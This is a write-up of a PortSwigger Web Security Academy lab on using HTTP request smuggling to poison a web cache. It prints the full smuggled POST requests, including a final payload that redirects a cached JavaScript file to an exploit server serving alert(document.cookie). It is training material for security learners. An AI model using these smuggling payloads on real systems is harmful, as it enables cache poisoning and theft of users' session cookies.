---
title: "Web Cache Poisoning via HTTP Request Smuggling | PortSwigger"
description: >-
  Web Cache Poisoning via HTTP Request Smuggling notes for PortSwigger Web Security Academy labs, including exploitation workflow, payload testing, Burp Suite validation, and remediation context.
icon: arrow-right-arrow-left
layout:
  width: default
  title:
    visible: true
  description:
    visible: false
  tableOfContents:
    visible: true
  outline:
    visible: true
  pagination:
    visible: false
  metadata:
    visible: true
  tags:
    visible: true
  actions:
    visible: true
---
# Web Cache Poisoning via HTTP Request Smuggling

### Exploiting HTTP Request Smuggling to Perform Web Cache Poisoning

{% embed URL="https://portswigger.net/web-security/request-smuggling/exploiting/lab-perform-web-cache-poisoning" %}

The front-end and back-end treat HTTP requests differently. /
The front-end **does not support chunked encoding** and some responses are **cached**.

The objective is to carry out an attack of **request smuggling** allowing to poison the cache**: in a subsequent query to a JavaScript file, the victim should be redirected to the exploit server, which will return a script displaying `document.cookie`.

The lab automatically simulates a victim user: all the few POST requests we send, the victim makes his own request.

#### Payload On Server

We prepare the malicious JavaScript response:

```javascript
HTTP/1.1 200 OK
Content-Type: text/javascript; charset=utf-8


alert(document.cookie);
```

<figure><img src="../../.gitbook/assets/{688B2736-C0F5-48E8-BB9B-1A9FA1348AF4}.png" alt=""><figcaption></figcaption></figure>

#### Information About tracking.js File

The resource is observed to be hidden for 30 seconds**

```javascript
Cache-Control: max-age=30
Age: 9
X-Cache: hit
Content-Length: 70

document.write('<img src="/resources/images/tracker.gif?page=post">');
```

<figure><img src="../../.gitbook/assets/{E0D1C846-9B3F-41B4-86C5-64492B192A04}.png" alt=""><figcaption></figcaption></figure>

#### Analysis of the Behaviour of the Post-next Button

* The `postId` parameter remains the same.
* By clicking, the application makes a redirect to the next post.

Example of a request that triggers this redirection:

<figure><img src="../../.gitbook/assets/image (326).png" alt=""><figcaption></figcaption></figure>

```http
POST / HTTP/1.1
Host: 0a5800f903d062e780880dfb00620034.web-security-academy.net
Content-Type: application/x-www-form-urlencoded
Content-Length: 46
Transfer-Encoding: chunked

0

GET /post/next?postId=3 HTTP/1.1
Test: A
```

<figure><img src="../../.gitbook/assets/{D0417941-AAAC-4DB7-ADEE-8672C4CC1334}.png" alt=""><figcaption></figcaption></figure>

#### Test: Injecting an Arbitrary Host Header

By replacing the host of the internal request:

```http
POST / HTTP/1.1
Host: 0a5800f903d062e780880dfb00620034.web-security-academy.net
Content-Type: application/x-www-form-urlencoded
Content-Length: 88
Transfer-Encoding: chunked

0

GET /post/next?postId=3 HTTP/1.1
Host: google.com
Content-Length: 11

test=test
```

<figure><img src="../../.gitbook/assets/{9374C948-EB94-42D9-926D-8C408050753D}.png" alt=""><figcaption></figcaption></figure>

<figure><img src="../../.gitbook/assets/{36D31FF1-CF50-4E40-8F5D-E481E16E0F0E}.png" alt=""><figcaption></figcaption></figure>

#### Final Payload to Redirect to Our Exploit Server

An internal GET request containing our controlled **Host** is injected:

```http
POST / HTTP/1.1
Host: 0a5800f903d062e780880dfb00620034.web-security-academy.net
Content-Type: application/x-www-form-urlencoded
Content-Length: 137
Transfer-Encoding: chunked

0

GET /post/next?postId=3 HTTP/1.1
Host: exploit-0a94005103f762a980690cd701e3004c.exploit-server.net
Content-Length: 20

test=test
```

As soon as the victim loads the cached JavaScript resource, the cache will return **for 30 seconds** our modified response, triggering:

```javascript
alert(document.cookie)
```

<figure><img src="../../.gitbook/assets/{860571D4-0B89-4DEC-B5B0-311E0187CFE7}.png" alt=""><figcaption></figcaption></figure>

<figure><img src="../../.gitbook/assets/{540403E5-0DAB-4B4B-87F9-9466F806A10A}.png" alt=""><figcaption></figcaption></figure>
